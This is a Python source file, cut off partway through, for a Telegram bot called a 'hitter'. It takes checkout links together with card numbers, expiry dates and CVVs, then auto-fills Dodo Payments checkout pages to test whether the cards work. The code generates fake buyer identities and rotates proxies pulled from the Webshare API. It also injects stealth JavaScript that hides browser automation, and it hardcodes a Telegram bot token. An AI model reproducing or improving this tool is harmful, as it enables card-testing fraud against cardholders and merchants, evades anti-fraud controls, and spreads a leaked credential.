#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter - v2.0

Flow:
  paste checkout link + card + exp + cvv -> bot replies with two buttons:
      [ Minimal ]  [ Two Step ]
  pick one -> bot fills that Dodo checkout layout and reports the result.

  Chrome opens visible during the hit (DODO_HEADLESS=1 to hide), billing
  country is hard-forced to US, random identity fills the rest, and the
  Telegram status message updates live at every step.

Requirements:
  pip install pyTelegramBotAPI playwright requests
  pip install requests[socks]          # only for socks5 proxies
  python -m playwright install chromium

Run:
  python dodo_hitter_v2.py
  set DODO_HEADLESS=0 to watch the browser
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
import socket
import ssl
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from html import escape
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import unquote, urlparse

import requests
import telebot
from telebot import apihelper
from telebot.types import CallbackQuery, InlineKeyboardButton, InlineKeyboardMarkup, Message
from playwright.async_api import Locator, Page, async_playwright

# ---------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PROXY_DB = os.path.join(BASE_DIR, "proxy_pool.json")
SETTINGS_DB = os.path.join(BASE_DIR, "settings.json")
TOKEN_FILE = os.path.join(BASE_DIR, "token.txt")

# fallback only - a live token beats a hardcoded one
_FALLBACK_TOKEN = "9220806761:AAHgxIGfMjNVtxEdnGweNW4ntBH0q54pads"


def _load_token() -> str:
    env = (os.getenv("DODO_BOT_TOKEN") or os.getenv("BOT_TOKEN") or "").strip()
    if env:
        return env
    try:
        if os.path.exists(TOKEN_FILE):
            with open(TOKEN_FILE, "r", encoding="utf-8") as f:
                tok = f.read().strip()
            if tok:
                return tok
    except Exception:
        pass
    return _FALLBACK_TOKEN


BOT_TOKEN = _load_token()

HEADLESS = os.getenv("DODO_HEADLESS", "0") not in ("0", "false", "no")
SLOWMO = int(os.getenv("DODO_SLOWMO", "0"))
# visible Chrome: one window at a time (multiple headed instances crash/OOM easily)
MAX_WORKERS = max(1, int(os.getenv("DODO_WORKERS", "3" if HEADLESS else "1")))
PROXY_RETRIES = max(1, int(os.getenv("DODO_RETRIES", "3")))
PROXY_PREFLIGHT = os.getenv("DODO_PROXY_PREFLIGHT", "1") not in ("0", "false", "no")
DIRECT_FALLBACK = os.getenv("DODO_DIRECT_FALLBACK", "0") not in ("0", "false", "no")
PENDING_TTL = 900
DEFAULT_COUNTRY = "US"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("dodo")

# ---------------------------------------------------------------
# IDENTITY DATA
# ---------------------------------------------------------------
FIRST_NAMES = [
    "James", "Olivia", "Liam", "Emma", "Noah", "Ava", "Mateo", "Sofia",
    "Lucas", "Isabella", "Arjun", "Priya", "Omar", "Fatima", "Hiro", "Yuki",
    "Luca", "Giulia", "Pierre", "Chloe", "Wei", "Mei", "Raj", "Ananya",
    "Carlos", "Elena", "Ethan", "Mia", "Benjamin", "Charlotte",
]
LAST_NAMES = [
    "Smith", "Johnson", "Williams", "Brown", "Garcia", "Martinez", "Lee",
    "Kim", "Patel", "Sharma", "Ali", "Hassan", "Tanaka", "Sato", "Rossi",
    "Ferrari", "Dubois", "Laurent", "Muller", "Schmidt", "Singh", "Chen",
    "Rodriguez", "Nguyen", "Wilson", "Anderson", "Taylor", "Thomas", "Moore",
    "Jackson",
]
EMAIL_DOMAINS = ["gmail.com", "outlook.com", "proton.me", "yahoo.com", "icloud.com"]

COUNTRY_NAMES = {
    "US": "United States", "GB": "United Kingdom", "CA": "Canada",
    "DE": "Germany", "FR": "France", "IN": "India", "AU": "Australia",
}

COUNTRY_DATA = {
    "US": {"name": "United States",
           "cities": ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix", "Philadelphia", "San Antonio", "San Diego", "Dallas", "San Jose"],
           "states": ["NY", "CA", "TX", "FL", "IL", "PA", "OH", "GA", "NC", "MI", "NJ", "VA", "WA", "AZ", "MA", "TN", "IN", "MO", "MD", "WI"],
           "postal_fmt": "us_zip"},
    "GB": {"name": "United Kingdom",
           "cities": ["London", "Manchester", "Birmingham", "Leeds", "Liverpool", "Glasgow", "Edinburgh", "Bristol", "Sheffield", "Newcastle"],
           "states": ["Greater London", "Greater Manchester", "West Midlands", "West Yorkshire", "Merseyside", "Tyne and Wear", "South Yorkshire"],
           "postal_fmt": "uk_postcode"},
    "CA": {"name": "Canada",
           "cities": ["Toronto", "Vancouver", "Montreal", "Calgary", "Ottawa", "Edmonton", "Winnipeg", "Quebec City", "Hamilton", "Halifax"],
           "states": ["ON", "QC", "BC", "AB", "MB", "SK", "NS", "NB", "NL", "PE"],
           "postal_fmt": "ca_postal"},
    "DE": {"name": "Germany",
           "cities": ["Berlin", "Munich", "Hamburg", "Frankfurt", "Cologne", "Stuttgart", "Dusseldorf", "Dortmund", "Essen", "Leipzig"],
           "states": ["Berlin", "Bayern", "Hamburg", "Hessen", "Nordrhein-Westfalen", "Baden-Wurttemberg", "Niedersachsen", "Sachsen"],
           "postal_fmt": "de_plz"},
    "FR": {"name": "France",
           "cities": ["Paris", "Lyon", "Marseille", "Toulouse", "Nice", "Nantes", "Strasbourg", "Montpellier", "Bordeaux", "Lille"],
           "states": ["Ile-de-France", "Auvergne-Rhone-Alpes", "Occitanie", "Nouvelle-Aquitaine", "Hauts-de-France", "Grand Est"],
           "postal_fmt": "fr_code"},
    "IN": {"name": "India",
           "cities": ["Mumbai", "Delhi", "Bangalore", "Hyderabad", "Chennai", "Kolkata", "Pune", "Ahmedabad", "Jaipur", "Lucknow"],
           "states": ["Maharashtra", "Delhi", "Karnataka", "Telangana", "Tamil Nadu", "West Bengal", "Gujarat", "Rajasthan", "Uttar Pradesh"],
           "postal_fmt": "in_pin"},
    "AU": {"name": "Australia",
           "cities": ["Sydney", "Melbourne", "Brisbane", "Perth", "Adelaide", "Gold Coast", "Canberra", "Newcastle", "Wollongong", "Hobart"],
           "states": ["NSW", "VIC", "QLD", "WA", "SA", "TAS", "ACT", "NT"],
           "postal_fmt": "au_postcode"},
}

US_STATE_NAMES = {
    "AL": "Alabama", "AK": "Alaska", "AZ": "Arizona", "AR": "Arkansas",
    "CA": "California", "CO": "Colorado", "CT": "Connecticut", "DE": "Delaware",
    "FL": "Florida", "GA": "Georgia", "HI": "Hawaii", "ID": "Idaho",
    "IL": "Illinois", "IN": "Indiana", "IA": "Iowa", "KS": "Kansas",
    "KY": "Kentucky", "LA": "Louisiana", "ME": "Maine", "MD": "Maryland",
    "MA": "Massachusetts", "MI": "Michigan", "MN": "Minnesota", "MS": "Mississippi",
    "MO": "Missouri", "MT": "Montana", "NE": "Nebraska", "NV": "Nevada",
    "NH": "New Hampshire", "NJ": "New Jersey", "NM": "New Mexico", "NY": "New York",
    "NC": "North Carolina", "ND": "North Dakota", "OH": "Ohio", "OK": "Oklahoma",
    "OR": "Oregon", "PA": "Pennsylvania", "RI": "Rhode Island", "SC": "South Carolina",
    "SD": "South Dakota", "TN": "Tennessee", "TX": "Texas", "UT": "Utah",
    "VT": "Vermont", "VA": "Virginia", "WA": "Washington", "WV": "West Virginia",
    "WI": "Wisconsin", "WY": "Wyoming", "DC": "District of Columbia",
}


def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip":
        return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"
        L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1, 9)}{random.choice(L)} {random.randint(1, 9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"
        L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0, 9)}{random.choice(L2)} {random.randint(0, 9)}{random.choice(L2)}{random.randint(0, 9)}"
    if fmt == "de_plz":
        return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code":
        return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin":
        return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode":
        return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"


def generate_identity(country: str = DEFAULT_COUNTRY) -> Dict[str, str]:
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    street = (
        f"{random.randint(1, 9999)} "
        f"{random.choice(['Main', 'Oak', 'Maple', 'Cedar', 'Pine', 'Elm', 'Washington', 'Lake', 'Hill', 'Park', 'River', 'Sunset'])} "
        f"{random.choice(['St', 'Ave', 'Rd', 'Blvd', 'Ln', 'Dr', 'Way', 'Ct'])}"
    )
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {
        "first": first,
        "last": last,
        "full_name": f"{first} {last}",
        "email": email,
        "street": street,
        "city": random.choice(data["cities"]),
        "state": random.choice(data["states"]),
        "postal": generate_postal(country),
        "country": country,
    }

# ---------------------------------------------------------------
# PARSER
# ---------------------------------------------------------------
def luhn_ok(digits: str) -> bool:
    if not digits.isdigit() or not (13 <= len(digits) <= 19):
        return False
    total = 0
    alt = False
    for ch in reversed(digits):
        n = int(ch)
        if alt:
            n *= 2
            if n > 9:
                n -= 9
        total += n
        alt = not alt
    return total % 10 == 0


def _find_card(tokens: List[str]) -> Tuple[Optional[str], List[int]]:
    """Grouped card detection. Prefers a Luhn-valid prefix, falls back to longest token."""
    for start in range(len(tokens)):
        if not re.fullmatch(r"\d{2,}", tokens[start]):
            continue
        acc = ""
        for end in range(start, min(start + 5, len(tokens))):
            if not re.fullmatch(r"\d+", tokens[end]):
                break
            acc += tokens[end]
            if 13 <= len(acc) <= 19 and luhn_ok(acc):
                return acc, list(range(start, end + 1))
            if len(acc) > 19:
                break
    best_idx = None
    for i, tok in enumerate(tokens):
        if re.fullmatch(r"\d{13,19}", tok):
            if best_idx is None or len(tok) > len(tokens[best_idx]):
                best_idx = i
    if best_idx is not None:
        return tokens[best_idx], [best_idx]
    return None, []


def parse_message(text: str) -> Tuple[Optional[Dict[str, str]], Optional[str]]:
    text = (text or "").strip()
    if not text:
        return None, "empty message"

    url_m = re.search(r'https?://[^\s<>"\']+', text)
    if not url_m:
        return None, "No checkout URL found"
    url = url_m.group(0).rstrip(".,;)")
    body = text.replace(url_m.group(0), " ")

    email = None
    em = re.search(r"[\w.\-+]+@[\w.\-]+\.\w+", body)
    if em:
        email = em.group(0)
        body = body.replace(email, " ")

    tokens = [t for t in re.split(r"[\s|;,\t]+", body) if t]
    if not tokens:
        return None, "No card fields found"

    card, card_idx = _find_card(tokens)
    if not card:
        return None, "No card number found"

    used = set(card_idx)
    date_val = None
    for i, tok in enumerate(tokens):
        if i in used:
            continue
        if re.fullmatch(r"\d{1,2}\s*[/\-]\s*\d{2,4}", tok):
            date_val = tok
            used.add(i)
            break

    month = year = None
    if date_val:
        dm = re.fullmatch(r"(\d{1,2})\s*[/\-]\s*(\d{2,4})", date_val)
        if dm:
            m = int(dm.group(1))
            y = dm.group(2)
            if 1 <= m <= 12:
                month = f"{m:02d}"
                year = y if len(y) == 4 else "20" + y

    rest = [t for i, t in enumerate(tokens) if i not in used]

    if month is None or year is None:
        for tok in rest:
            if month is None and re.fullmatch(r"\d{1,2}", tok) and 1 <= int(tok) <= 12:
                month = f"{int(tok):02d}"
                continue
            if year is None and re.fullmatch(r"\d{2}", tok) and 20 <= int(tok) <= 40:
                year = "20" + tok
                continue
            if year is None and re.fullmatch(r"\d{4}", tok) and 2020 <= int(tok) <= 2040:
                year = tok
                continue

    cvv = None
    skip = {month, year, year[-2:] if year else None}
    for tok in rest:
        if re.fullmatch(r"\d{3,4}", tok) and tok not in skip:
            cvv = tok
            break

    if month is None or year is None:
        return None, f"Missing expiry (month={month}, year={year})"
    if cvv is None:
        return None, "Missing CVV"
    if not (2020 <= int(year) <= 2040):
        return None, f"Expiry year out of range ({year})"

    return {
        "url": url,
        "card": card,
        "month": month,
        "year": year,
        "cvv": cvv,
        "email": email,
    }, None


# ---------------------------------------------------------------
# PROXY MANAGER
# ---------------------------------------------------------------
PROXY_SCHEMES = ("http", "https", "socks5")


def normalize_proxy(raw: str) -> Optional[str]:
    raw = (raw or "").strip()
    if not raw:
        return None
    if "://" not in raw:
        raw = "http://" + raw
    try:
        u = urlparse(raw)
    except Exception:
        return None
    if not u.hostname or not u.port:
        return None
    if u.scheme.lower() not in PROXY_SCHEMES:
        return None
    if not (0 < int(u.port) < 65536):
        return None
    return f"{u.scheme.lower()}://{u.netloc}"


def mask_proxy(proxy_url: Optional[str]) -> str:
    if not proxy_url:
        return "direct"
    try:
        u = urlparse(proxy_url)
        if u.username or u.password:
            host = u.hostname or ""
            port = f":{u.port}" if u.port else ""
            return f"{u.scheme}://{u.username or ''}:***@{host}{port}"
        return proxy_url
    except Exception:
        return str(proxy_url)


def proxy_to_playwright(proxy_url: str) -> Optional[Dict[str, str]]:
    if not proxy_url:
        return None
    try:
        u = urlparse(proxy_url)
        if not u.hostname or not u.port:
            return None
        conf = {"server": f"{u.scheme}://{u.hostname}:{u.port}"}
        if u.username:
            conf["username"] = unquote(u.username)
        if u.password:
            conf["password"] = unquote(u.password)
        return conf
    except Exception:
        return None


def probe_proxy(proxy_url: str, timeout: int = 5) -> Tuple[bool, Optional[float], str]:
    ok, why = proxy_preflight(proxy_url, timeout=min(timeout, 6))
    if not ok:
        return False, None, why
    t0 = time.time()
    try:
        r = requests.get(
            "https://api.ipify.org?format=json",
            proxies={"http": proxy_url, "https": proxy_url},
            timeout=timeout,
        )
        if r.status_code == 200 and r.text.strip():
            return True, round(time.time() - t0, 2), r.text.strip()[:80]
        return False, None, f"HTTP {r.status_code}"
    except Exception as e:
        return False, None, str(e)[:100]


def proxy_preflight(
    proxy_url: str,
    target_host: str = "checkout.dodopayments.com",
    target_port: int = 443,
    timeout: float = 3.5,
) -> Tuple[bool, str]:
    """Open the same CONNECT tunnel Chrome needs, before launching any browser.

    This is what catches ERR_TUNNEL_CONNECTION_FAILED / dead Webshare proxies
    without opening and instantly closing Chrome windows.
    """
    try:
        u = urlparse(proxy_url)
        if not u.hostname or not u.port:
            return False, "bad proxy url"
        scheme = (u.scheme or "http").lower()
        sock = socket.create_connection((u.hostname, int(u.port)), timeout=timeout)
        try:
            if scheme == "socks5":
                return True, "tcp ok"
            if scheme == "https":
                sock = ssl.create_default_context().wrap_socket(sock, server_hostname=u.hostname)
            req = (
                f"CONNECT {target_host}:{target_port} HTTP/1.1\r\n"
                f"Host: {target_host}:{target_port}\r\n"
            )
            if u.username:
                cred = f"{unquote(u.username)}:{unquote(u.password or '')}"
                token = base64.b64encode(cred.encode("utf-8")).decode("ascii")
                req += f"Proxy-Authorization: Basic {token}\r\n"
            req += "Proxy-Connection: keep-alive\r\n\r\n"
            sock.sendall(req.encode("latin1"))
            sock.settimeout(timeout)
            data = sock.recv(400).decode("latin1", "ignore")
            first = data.split("\r\n", 1)[0] if data else "no response"
            if " 200" in first:
                return True, "tunnel ok"
            if "402" in first:
                return False, "proxy plan expired / payment required (402)"
            if "407" in first:
                return False, "proxy auth rejected (407)"
            if "403" in first:
                return False, "proxy refused tunnel (403)"
            if " 5" in first[:12]:
                return False, f"proxy provider error: {first[:60]}"
            return False, f"tunnel refused: {first[:70]}"
        finally:
            try:
                sock.close()
            except Exception:
                pass
    except socket.timeout:
        return False, "proxy connect timeout"
    except OSError as e:
        return False, f"proxy connect failed: {str(e)[:70]}"
    except Exception as e:
        return False, f"proxy check error: {str(e)[:70]}"


class ProxyManager:
    def __init__(self, pool_path: str, settings_path: str):
        self.pool_path = pool_path
        self.settings_path = settings_path
        self._lock = threading.RLock()
        self._rr = -1
        self.pool: List[Dict[str, Any]] = []
        self.settings: Dict[str, Any] = {
            "mode": "rotate",
            "webshare_key": "",
            "rotating_endpoint": "",
        }
        self._load()

    # -- persistence ------------------------------------------
    def _load(self):
        with self._lock:
            if os.path.exists(self.pool_path):
                try:
                    with open(self.pool_path, "r", encoding="utf-8") as f:
                        raw = json.load(f)
                    if isinstance(raw, list):
                        for item in raw:
                            if isinstance(item, str):
                                url = normalize_proxy(item)
                                if url:
                                    self.pool.append(self._entry(url))
                            elif isinstance(item, dict) and item.get("url"):
                                url = normalize_proxy(item["url"])
                                if url:
                                    entry = self._entry(url)
                                    entry.update({k: v for k, v in item.items() if k != "url"})
                                    self.pool.append(entry)
                except Exception as e:
                    log.warning("proxy pool load failed: %s", e)
            if os.path.exists(self.settings_path):
                try:
                    with open(self.settings_path, "r", encoding="utf-8") as f:
                        data = json.load(f)
                    if isinstance(data, dict):
                        self.settings.update(data)
                except Exception as e:
                    log.warning("settings load failed: %s", e)

    def _atomic_write(self, path: str, data: Any):
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        os.replace(tmp, path)

    def _save(self):
        try:
            self._atomic_write(self.pool_path, self.pool)
        except Exception as e:
            log.warning("proxy pool save failed: %s", e)

    def _save_settings(self):
        try:
            self._atomic_write(self.settings_path, self.settings)
        except Exception as e:
            log.warning("settings save failed: %s", e)

    @staticmethod
    def _entry(url: str) -> Dict[str, Any]:
        return {
            "url": url,
            "alive": None,
            "latency": None,
            "checks": 0,
            "fails": 0,
            "last_check": None,
        }

    # -- pool ops ---------------------------------------------
    def add(self, raw: str) -> Tuple[bool, str]:
        url = normalize_proxy(raw)
        if not url:
            return False, f"bad proxy format: {raw[:50]}"
        with self._lock:
            if any(p["url"] == url for p in self.pool):
                return False, "already in pool"
            self.pool.append(self._entry(url))
            self._save()
        return True, "added"

    def add_many(self, raws: List[str]) -> Tuple[int, int, int]:
        added = dup = bad = 0
        for raw in raws:
            ok, reason = self.add(raw)
            if ok:
                added += 1
            elif reason == "already in pool":
                dup += 1
            else:
                bad += 1
        return added, dup, bad

    def remove(self, raw: str) -> bool:
        url = normalize_proxy(raw)
        if not url:
            return False
        with self._lock:
            before = len(self.pool)
            self.pool = [p for p in self.pool if p["url"] != url]
            if len(self.pool) != before:
                self._save()
                return True
        return False

    def clear(self):
        with self._lock:
            self.pool = []
            self._rr = -1
            self._save()

    def clear_dead(self) -> int:
        with self._lock:
            before = len(self.pool)
            self.pool = [p for p in self.pool if p.get("alive") is not False]
            removed = before - len(self.pool)
            if removed:
                self._save()
            return removed

    def stats(self) -> Dict[str, int]:
        with self._lock:
            total = len(self.pool)
            alive = sum(1 for p in self.pool if p.get("alive") is True)
            dead = sum(1 for p in self.pool if p.get("alive") is False)
            unchecked = total - alive - dead
        return {"total": total, "alive": alive, "dead": dead, "unchecked": unchecked}

    def list_text(self, limit: int = 20) -> str:
        with self._lock:
            if not self.pool:
                return "Pool is empty."
            lines = []
            for i, p in enumerate(self.pool[:limit]):
                state = {True: "OK  ", False: "DEAD", None: "?   "}[p.get("alive")]
                lat = f"{p['latency']:>5}s" if p.get("latency") else "    -s"
                lines.append(f"{i + 1:>2}. {state} {lat}  {mask_proxy(p['url'])}")
            if len(self.pool) > limit:
                lines.append(f"... {len(self.pool) - limit} more")
            return "\n".join(lines)

    def set_mode(self, mode: str) -> str:
        mode = mode if mode in ("rotate", "random") else "rotate"
        with self._lock:
            self.settings["mode"] = mode
            self._save_settings()
        return mode

    def set_rotating_endpoint(self, url: Optional[str]):
        with self._lock:
            if url:
                norm = normalize_proxy(url)
                self.settings["rotating_endpoint"] = norm or ""
            else:
                self.settings["rotating_endpoint"] = ""
            self._save_settings()

    def rotating_endpoint(self) -> str:
        with self._lock:
            return self.settings.get("rotating_endpoint") or ""

    def next_proxy(self) -> Optional[str]:
        with self._lock:
            rot = self.settings.get("rotating_endpoint")
            if rot:
                return rot
            if not self.pool:
                return None
            if self.settings.get("mode") == "random":
                alive = [p for p in self.pool if p.get("alive") is not False]
                pool = alive or self.pool
                return random.choice(pool)["url"]
            n = len(self.pool)
            for _ in range(n):
                self._rr = (self._rr + 1) % n
                p = self.pool[self._rr]
                if p.get("alive") is not False:
                    return p["url"]
            for p in self.pool:
                p["alive"] = None
                p["fails"] = 0
            self._rr = 0
            return self.pool[0]["url"] if self.pool else None

    def next_batch(self, n: int) -> List[str]:
        """Return up to n distinct proxy URLs, skipping known-dead nodes."""
        with self._lock:
            rot = self.settings.get("rotating_endpoint")
            if rot:
                return [rot]
            if not self.pool:
                return []
            pool = [p for p in self.pool if p.get("alive") is not False]
            if not pool:
                for p in self.pool:
                    p["alive"] = None
                    p["fails"] = 0
                pool = list(self.pool)
            size = len(pool)
            out: List[str] = []
            if self.settings.get("mode") == "random":
                sample = random.sample(pool, min(n, size))
                return [p["url"] for p in sample]
            for k in range(min(n, size)):
                self._rr = (self._rr + 1) % size
                out.append(pool[self._rr]["url"])
            return out

    def is_fresh_alive(self, url: Optional[str], max_age_s: int = 300) -> bool:
        if not url:
            return False
        with self._lock:
            for p in self.pool:
                if p["url"] != url:
                    continue
                if p.get("alive") is not True:
                    return False
                last = p.get("last_check") or 0
                return (time.time() - last) <= max_age_s
        return False

    def mark(self, url: Optional[str], ok: bool, latency: Optional[float] = None, hard_fail: bool = False):
        if not url or url == self.rotating_endpoint():
            return
        with self._lock:
            for p in self.pool:
                if p["url"] != url:
                    continue
                p["checks"] = int(p.get("checks") or 0) + 1
                p["last_check"] = int(time.time())
                if ok:
                    p["alive"] = True
                    p["fails"] = 0
                    if latency is not None:
                        p["latency"] = latency
                else:
                    p["fails"] = int(p.get("fails") or 0) + 1
                    if hard_fail:
                        p["alive"] = False
                break
            self._save()

    def check_all(self, timeout: int = 8, progress=None) -> Dict[str, int]:
        with self._lock:
            items = [p["url"] for p in self.pool]
        total = len(items)
        if not total:
            return {"total": 0, "alive": 0, "dead": 0}
        done = 0
        with ThreadPoolExecutor(max_workers=min(20, total)) as ex:
            futs = {ex.submit(probe_proxy, url, timeout): url for url in items}
            for fut in as_completed(futs):
                url = futs[fut]
                try:
                    ok, lat, _info = fut.result()
                except Exception:
                    ok, lat = False, None
                self.mark(url, ok, lat, hard_fail=not ok)
                done += 1
                if progress:
                    try:
                        progress(done, total)
                    except Exception:
                        pass
        s = self.stats()
        return {"total": s["total"], "alive": s["alive"], "dead": s["dead"]}


PROXIES = ProxyManager(PROXY_DB, SETTINGS_DB)

# ---------------------------------------------------------------
# WEBSHARE
# ---------------------------------------------------------------
def fetch_webshare_direct(api_key: str, page_size: int = 100) -> List[str]:
    """Pull the direct (non-rotating) proxy list from the Webshare v2 API."""
    out: List[str] = []
    page = 1
    headers = {"Authorization": f"Token {api_key}"}
    while True:
        r = requests.get(
            "https://proxy.webshare.io/api/v2/proxy/list/",
            params={"mode": "direct", "page": page, "page_size": page_size},
            headers=headers,
            timeout=25,
        )
        if r.status_code == 401:
            raise RuntimeError("Webshare rejected the API key (401)")
        if r.status_code != 200:
            raise RuntimeError(f"Webshare HTTP {r.status_code}: {r.text[:120]}")
        data = r.json()
        for item in data.get("results", []) or []:
            host = item.get("proxy_address")
            port = item.get("port")
            user = item.get("username")
            pwd = item.get("password")
            if host and port:
                if user and pwd:
                    out.append(f"http://{user}:{pwd}@{host}:{port}")
                else:
                    out.append(f"http://{host}:{port}")
        if not data.get("next") or page >= 20:
            break
        page += 1
    return out


# ---------------------------------------------------------------
# PLAYWRIGHT SELECTORS
# ---------------------------------------------------------------
CARD_NUMBER_SELECTORS = [
    'input[autocomplete="cc-number"]',
    'input[data-elements-stable-field-name="cardNumber"]',
    'input[name*="cardnumber" i]',
    'input[name*="card-number" i]',
    'input[name="cardNumber"]',
    'input[id*="cardNumber" i]',
    'input[placeholder="Card number"]',
    'input[placeholder*="card number" i]',
    'input[inputmode="numeric"][aria-label*="card number" i]',
]

CARD_EXP_SELECTORS = [
    'input[autocomplete="cc-exp"]',
    'input[data-elements-stable-field-name="cardExpiry"]',
    'input[name*="expir" i]',
    'input[id*="expir" i]',
    'input[placeholder*="MM / YY" i]',
    'input[placeholder*="MM/YY" i]',
    'input[placeholder="MM / YY"]',
    'input[placeholder="MM/YY"]',
]

CARD_CVC_SELECTORS = [
    'input[autocomplete="cc-csc"]',
    'input[data-elements-stable-field-name="cardCvc"]',
    'input[name*="cvc" i]',
    'input[name*="cvv" i]',
    'input[id*="cvc" i]',
    'input[id*="cvv" i]',
    'input[placeholder*="CVC" i]',
    'input[placeholder*="CVV" i]',
]

CONTINUE_SELECTORS = [
    'button:has-text("Continue to Payment")',
    'button:has-text("Continue to payment")',
    'button[type="submit"]:has-text("Continue")',
    'button:has-text("Continue")',
]

STEALTH_JS = """
Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] });
Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] });
window.chrome = window.chrome || { runtime: {} };
"""


# ---------------------------------------------------------------
# FILL HELPERS
# ---------------------------------------------------------------
async def human_type(locator: Locator, text: str, delay: Tuple[int, int] = (0, 1)):
    try:
        await locator.click(timeout=2000)
    except Exception:
        pass
    try:
        await locator.fill("")
    except Exception:
        pass
    d = random.randint(delay[0], delay[1])
    try:
        await locator.press_sequentially(str(text), delay=d)
        return
    except Exception:
        pass
    try:
        await locator.type(str(text), delay=d)
        return
    except Exception:
        pass
    try:
        await locator.fill(str(text))
    except Exception:
        pass


async def react_commit(locator: Locator, value: str):
    try:
        await locator.evaluate(
            """(el, val) => {
                const d = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value');
                if (d && d.set) { d.set.call(el, val); } else { el.value = val; }
                el.dispatchEvent(new Event('input', { bubbles: true }));
                el.dispatchEvent(new Event('change', { bubbles: true }));
                el.dispatchEvent(new Event('focusout', { bubbles: true }));
            }""",
            str(value),
        )
    except Exception:
        pass


async def find_field(page: Page, selectors: List[str], timeout: int = 400) -> Optional[Locator]:
    # count() is instant, so missing selectors never burn the visibility timeout
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.count() == 0:
                continue
            if await loc.is_visible(timeout=timeout):
                return loc
        except Exception:
            continue
    main = page.main_frame
    for frame in page.frames:
        if frame == main:
            continue
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.count() == 0:
                    continue
                if await loc.is_visible(timeout=timeout):
                    return loc
            except Exception:
                continue
    return None


async def fill_select(loc: Locator, value: str, label: Optional[str] = None) -> bool:
    candidates = [c for c in (label, value) if c]
    for cand in candidates:
        for kwargs in ({"label": cand}, {"value": cand}):
            try:
                await loc.select_option(**kwargs)
                return True
            except Exception:
                continue
    try:
        opts = await loc.evaluate(
            "el => Array.from(el.options || []).map(o => ({v: o.value, t: (o.textContent || '').trim()}))"
        )
        want = (label or value or "").lower()
        for o in opts:
            if o["t"].lower() == want or o["v"].lower() == (value or "").lower():
                await loc.select_option(value=o["v"])
                return True
    except Exception:
        pass
    return False


async def try_fill(loc: Locator, value: str, label: str, type_chars: bool = False) -> bool:
    try:
        if not await loc.is_visible(timeout=250):
            return False
        tag = (await loc.evaluate("el => el.tagName.toLowerCase()")) or ""
        typ = (await loc.get_attribute("type") or "").lower()
        if tag == "select":
            ok = await fill_select(loc, value)
            if ok:
                try:
                    await loc.evaluate("el => el.setAttribute('data-kf','1')")
                except Exception:
                    pass
            return ok
        if tag not in ("input", "textarea"):
            return False
        if typ in ("checkbox", "radio", "hidden", "submit", "button", "file", "image", "password"):
            return False

        marked = (await loc.get_attribute("data-kf")) == "1"
        existing = ""
        try:
            existing = await loc.input_value() or ""
        except Exception:
            existing = ""
        existing = str(existing).strip()
        if existing and (marked or existing == str(value).strip()):
            return True
        if marked and not existing:
            try:
                await loc.evaluate("el => el.removeAttribute('data-kf')")
            except Exception:
                pass
        # card/masked fields type char-by-char; everything else uses fast fill()
        if type_chars:
            await human_type(loc, value)
        else:
            try:
                await loc.fill(str(value), timeout=2000)
            except Exception:
                await human_type(loc, value)
        current = ""
        try:
            current = await loc.input_value()
        except Exception:
            try:
                current = await loc.get_attribute("value") or ""
            except Exception:
                current = ""
        if not str(current).strip():
            # typing was swallowed (React controlled field) - drive the native setter
            await react_commit(loc, value)
            try:
                current = await loc.input_value()
            except Exception:
                current = ""
        if str(current).strip():
            try:
                await loc.evaluate("el => el.setAttribute('data-kf','1')")
            except Exception:
                pass
            log.info("%s -> %s", label, str(current)[:45])
            return True
        return False
    except Exception as e:
        log.debug("try_fill %s failed: %s", label, e)
        return False


async def scan_by_keywords(page: Page, include: List[str], exclude: Tuple[str, ...] = ()) -> Optional[Locator]:
    for frame in page.frames:
        try:
            inputs = frame.locator("input, select, textarea")
            count = await inputs.count()
        except Exception:
            continue
        for i in range(min(count, 30)):
            el = inputs.nth(i)
            try:
                if not await el.is_visible(timeout=40):
                    continue
                if (await el.get_attribute("data-kf")) == "1":
                    continue
                typ = (await el.get_attribute("type") or "text").lower()
                if typ in ("hidden", "submit", "button", "checkbox", "radio", "file", "image"):
                    continue
                hay = " ".join(
                    filter(
                        None,
                        [
                            await el.get_attribute("placeholder"),
                            await el.get_attribute("name"),
                            await el.get_attribute("id"),
                            await el.get_attribute("aria-label"),
                            await el.get_attribute("autocomplete"),
                            await el.get_attribute("data-testid"),
                        ],
                    )
                ).lower()
                if not hay:
                    continue
                if any(x in hay for x in exclude):
                    continue
                if any(k in hay for k in include):
                    return el
            except Exception:
                continue
    return None


FAST_IDENTITY_JS = """
(p) => {
  const res = {filled: [], found: []};
  const seen = new Set();
  const visible = (el) => {
    if (!el || el.disabled) return false;
    const r = el.getBoundingClientRect();
